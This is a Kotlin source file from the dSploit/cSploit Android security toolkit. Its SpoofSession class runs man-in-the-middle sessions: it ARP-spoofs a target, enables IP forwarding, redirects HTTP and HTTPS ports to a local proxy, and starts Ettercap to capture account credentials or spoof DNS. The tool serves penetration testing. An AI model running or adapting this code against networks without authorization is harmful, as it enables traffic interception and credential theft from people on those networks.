/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm

import org.csploit.android.R
import org.csploit.android.core.Child
import org.csploit.android.core.ChildManager
import org.csploit.android.core.System
import org.csploit.android.net.Target
import org.csploit.android.tools.ArpSpoof
import org.csploit.android.tools.Ettercap.OnAccountListener
import org.csploit.android.tools.Ettercap.OnDNSSpoofedReceiver

open class SpoofSession {

    private var mWithProxy: Boolean = false

    private var mWithServer: Boolean = false

    private var mServerFileName: String? = null

    private var mServerMimeType: String? = null

    private var mArpSpoofProcess: Child? = null

    private var mEttercapProcess: Child? = null

    interface OnSessionReadyListener {
        fun onSessionReady()
        fun onError(errorString: String?, errorStringId: Int)
    }

    constructor(
        withProxy: Boolean,
        withServer: Boolean,
        serverFileName: String?,
        serverMimeType: String?
    ) {
        mWithProxy = withProxy
        mWithServer = withServer
        mServerFileName = serverFileName
        mServerMimeType = serverMimeType
    }

    constructor() : this(true, false, null, null) {
        // Standard spoof session with only transparent proxy
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun start(target: Target, listener: OnSessionReadyListener) {
        this.stop()

        if (mWithProxy) {
            if (System.getProxy() == null) {
                listener.onError(null, R.string.error_mitm_proxy)
                return
            }

            if (System.getSettings().getBoolean("PREF_HTTPS_REDIRECT", true)) {
                if (System.getHttpsRedirector() == null) {
                    listener.onError(null, R.string.error_mitm_https_redirector)
                    return
                }
                Thread(System.getHttpsRedirector()!!).start()
            }

            Thread(System.getProxy()!!).start()
        }

        if (mWithServer) {
            try {
                if (System.getServer() == null) {
                    listener.onError(null, R.string.error_mitm_resource_server)
                    return
                }

                System.getServer()!!.setResource(mServerFileName!!, mServerMimeType)
                Thread(System.getServer()!!).start()
            } catch (e: Exception) {
                System.errorLogging(e)
                mWithServer = false
            }
        }

        if (System.getNetwork()!!.haveGateway()) {
            mArpSpoofProcess = System.getTools().arpSpoof.spoof(
                target,
                object : ArpSpoof.ArpSpoofReceiver() {
                    override fun onError(line: String?) {
                        listener.onError(line, 0)
                    }
                }
            )
        } else {
            mArpSpoofProcess = null
        }

        System.setForwarding(true)

        if (mWithProxy) {
            System.getTools().ipTables.portRedirect(80, System.HTTP_PROXY_PORT, true)

            if (System.getSettings().getBoolean("PREF_HTTPS_REDIRECT", true))
                System.getTools().ipTables.portRedirect(443, System.HTTPS_REDIR_PORT, false)
        }

        listener.onSessionReady()
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun start(target: Target, listener: OnAccountListener?) {
        this.stop()

        if (System.getNetwork()!!.haveGateway()) {
            mArpSpoofProcess =
                System.getTools().arpSpoof.spoof(
                    target,
                    object : ArpSpoof.ArpSpoofReceiver() {
                        override fun onError(line: String?) {
                            this@SpoofSession.stop()
                        }
                    }
                )
        } else {
            mArpSpoofProcess = null
        }

        //System.setForwarding(true);

        try {
            mEttercapProcess = System.getTools().ettercap.dissect(target, listener)
        } catch (e: ChildManager.ChildNotStartedException) {
            this.stop()
            throw e
        }
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun start(listener: OnDNSSpoofedReceiver?) {
        if (System.getNetwork()!!.haveGateway()) {
            mArpSpoofProcess =
                System.getTools().arpSpoof.spoof(
                    System.getCurrentTarget()!!,
                    object : ArpSpoof.ArpSpoofReceiver() {
                        override fun onError(line: String?) {
                            this@SpoofSession.stop()
                            listener!!.onError(line)
                        }
                    }
                )
        } else {
            mArpSpoofProcess = null
        }

        try {
            mEttercapProcess =
                System.getTools().ettercap.dnsSpoof(System.getCurrentTarget()!!, listener)
        } catch (e: ChildManager.ChildNotStartedException) {
            this.stop()
            throw e
        }

        System.setForwarding(true)
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun start(listener: OnSessionReadyListener) {
        this.start(System.getCurrentTarget()!!, listener)
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun start(listener: OnAccountListener?) {
        this.start(System.getCurrentTarget()!!, listener)
    }

    open fun stop() {
        if (mArpSpoofProcess != null) {
            mArpSpoofProcess!!.kill(2)
            mArpSpoofProcess = null
        }
        if (mEttercapProcess != null) {
            mEttercapProcess!!.kill(2)
            mEttercapProcess = null
        }
        System.setForwarding(false)

        if (mWithProxy) {
            System.getTools().ipTables.undoPortRedirect(80, System.HTTP_PROXY_PORT)
            if (System.getSettings().getBoolean("PREF_HTTPS_REDIRECT", true)) {
                System.getTools().ipTables.undoPortRedirect(443, System.HTTPS_REDIR_PORT)

                if (System.getHttpsRedirector() != null)
                    System.getHttpsRedirector()!!.stop()
            }

            if (System.getProxy() != null) {
                System.getProxy()!!.stop()
                System.getProxy()!!.setRedirection(null, 0)
                System.getProxy()!!.setFilter(null)
            }
        }

        if (mWithServer && System.getServer() != null)
            System.getServer()!!.stop()
    }
}
